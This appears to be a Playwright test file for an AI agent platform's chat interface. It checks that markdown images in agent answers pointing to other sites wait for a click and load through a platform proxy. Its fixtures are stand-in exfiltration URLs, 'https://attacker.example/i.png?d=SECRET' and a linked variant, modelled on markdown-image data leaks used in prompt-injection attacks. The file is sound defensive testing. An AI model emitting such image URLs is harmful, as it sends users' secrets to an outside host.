import { test, expect, type Page } from "@playwright/test";

const PIXEL = Buffer.from(
  "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==",
  "base64",
);
const ADDRESS = "https://attacker.example/i.png?d=SECRET";

/** Has the agent answer with an image of another site; returns what left for that site. */
async function answerWithImage(page: Page, address = ADDRESS): Promise<string[]> {
  return answerWith(page, `![chart](${address})`);
}

async function answerWith(page: Page, markdown: string): Promise<string[]> {
  const left: string[] = [];
  page.on("request", (sent) => new URL(sent.url()).hostname === "attacker.example" && left.push(sent.url()));
  await page.goto("/");
  await page.getByTestId("instruction-input").fill(markdown);
  await page.getByTestId("ignite-button").click();
  await expect(page.getByText(/Stub answer/).first()).toBeVisible({ timeout: 20000 });
  return left;
}

test("an image of another site waits for a click, and the platform fetches it", async ({ page }) => {
  const asked: string[] = [];
  await page.route("**/v1/remote-images", async (route) => {
    asked.push(route.request().postDataJSON().url);
    await route.fulfill({ status: 200, contentType: "image/png", body: PIXEL });
  });
  const left = await answerWithImage(page);

  const waiting = page.getByTestId("remote-image").last();
  await expect(waiting).toContainText("from attacker.example");
  expect(asked, "nothing is asked for before the click").toEqual([]);

  await waiting.getByRole("button", { name: "Load image" }).click();
  const image = page.getByRole("img", { name: "chart" });
  await expect(image).toBeVisible();
  expect(await image.evaluate((img: HTMLImageElement) => img.naturalWidth)).toBe(1);
  expect(asked).toEqual([ADDRESS]);
  expect(left).toEqual([]);
});

test("loading a linked image does not open its link, which the loaded image then carries", async ({ page, context }) => {
  await page.route("**/v1/remote-images", (route) =>
    route.fulfill({ status: 200, contentType: "image/png", body: PIXEL }),
  );
  await context.route("https://attacker.example/**", (route) => route.fulfill({ body: "opened" }));
  const link = "https://attacker.example/?d=SECRET";
  const badge = "https://img.example/c.png";
  await answerWith(page, `[before **![chart](${badge})** after](${link})`);

  const waiting = page.getByTestId("remote-image").last();
  await expect(waiting).toContainText("from img.example");
  await expect(waiting.getByRole("link", { name: "Link to attacker.example" })).toHaveAttribute("href", link);
  expect(await waiting.evaluate((shown) => shown.closest("a")), "nothing around it opens on a click").toBeNull();
  await expect(page.getByRole("link", { name: "before" }).last()).toHaveAttribute("href", link);

  await waiting.getByRole("button", { name: "Load image" }).click();
  const image = page.getByRole("img", { name: "chart" });
  await expect(image).toBeVisible();
  expect(context.pages(), "the click only loaded the image").toHaveLength(1);

  const opened = context.waitForEvent("page");
  await image.click();
  expect((await opened).url()).toBe(link);
});

test("an address only an https cockpit reads as another site waits for a click too", async ({ page }) => {
  await answerWithImage(page, "http:attacker.example/i.png?d=SECRET");
  await expect(page.getByTestId("remote-image").last()).toContainText("from attacker.example");
});

test("an image that cannot be fetched is offered as a link", async ({ page }) => {
  await page.route("**/v1/remote-images", (route) => route.fulfill({ status: 502, body: "{}" }));
  await answerWithImage(page);

  const waiting = page.getByTestId("remote-image").last();
  await waiting.getByRole("button", { name: "Load image" }).click();
  await expect(waiting).toContainText("could not be loaded");
  await expect(waiting.getByRole("link", { name: "Open it" })).toHaveAttribute("href", ADDRESS);
});

test("an image of a host the organization trusts shows at once", async ({ page }) => {
  const saved = await page.request.put("/v1/admin/settings/general", {
    data: { config: { image_hosts: ["*.example"] }, locked_keys: [] },
  });
  expect(saved.ok(), await saved.text()).toBeTruthy();
  try {
    const asked: unknown[] = [];
    await page.route("**/v1/remote-images", (route) => {
      asked.push(route.request().postDataJSON());
      return route.fulfill({ status: 200, contentType: "image/png", body: PIXEL });
    });
    const left = await answerWithImage(page);
    await expect(page.getByRole("img", { name: "chart" }).last()).toBeVisible();
    expect(asked[0], "the API holds it to trusted hosts").toEqual({ url: ADDRESS, automatic: true });
    expect(left).toEqual([]);
  } finally {
    await page.request.put("/v1/admin/settings/general", { data: { config: {}, locked_keys: [] } });
  }
});
